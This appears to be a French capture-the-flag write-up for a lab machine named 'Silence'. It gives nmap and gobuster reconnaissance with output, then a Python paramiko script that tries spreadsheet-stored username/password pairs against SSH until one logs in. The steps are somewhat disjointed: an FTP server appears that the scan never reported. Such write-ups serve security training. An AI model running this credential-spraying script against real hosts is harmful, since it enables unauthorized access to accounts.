# <Silence>
d'emblée j'ai effectué un nmap pour scanner les ports de la machine.
```bash
nmap <addr> -p- --min-rate 1000 -T4
```
 j'ai trouvé 2 ports, un serveur SSH sur le port 22 et un autre serveur http sur le port 80. C'est une landing-page avec un gobsster j'ai pu trouvé un sous dossier.
```bash
gobuster dir -u <addr> -w /usr/share/wordlists/dirb/common.txt
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.0.28
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 315]
.htaccess            (Status: 403) [Size: 315]
.htpasswd            (Status: 403) [Size: 315]
hidden               (Status: 301) [Size: 349] [--> http://10.10.0.28/hidden/]
index.html           (Status: 200) [Size: 757]
server-status        (Status: 403) [Size: 315]
Progress: 4613 / 4613 (100.00%)
===============================================================
Finished
===============================================================
```
dans ce dossier 
Ensuite je me suis connecté au serveur FTP j'ai constaté qu'il y avait un fichier zip contenant 2 fichiers
```bash
unzip stats.zip                      
Archive:  stats.zip
  inflating: ClimbersStats.xlsx.gpg  
  inflating: .hidden-key 
```
le fichier .gpg était vérouillé par la clé .hidden-key ce fichier excel contient un des ussernames et passwords pour tester ces combinaisons j'ai scripté ce test
```python
import paramiko
import pandas as pd


dataframe = pd.read_excel('./ClimbersStats.xlsx')
ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
for i in range(len(dataframe)):
    try:
        username = str(dataframe.loc[i,"Username"])
        password = str(dataframe.loc[i,"Password"])
        ssh.connect("""<addr>""",username=username,password=password)

        print("connexion établie..")
        print("username: " + username)
        print("password: " + password)
    except paramiko.AuthenticationException as e:
        print("---"*3," ERREUR AUTH ","---"*3)
        print(e)
        print("username: " + username)
        print("password: " + password)
    except paramiko.SSHException as e:
        print("---"*3," ERREUR SSH ","---"*3)
        print(e)
        print("username: " + username)
        print("password: " + password)
    except Exception as e:
        print("---"*3," ERREUR EXEP ","---"*3)
        print(e)
        print("username: " + username)
        print("password: " + password)
    finally:
        ssh.close()
```
on voit que l'user janja arrive à ce connecter et je peux acceder au fichier user.txt


# Tools used
- NMAP
- PYTHON3
- NAVIGATEUR WEB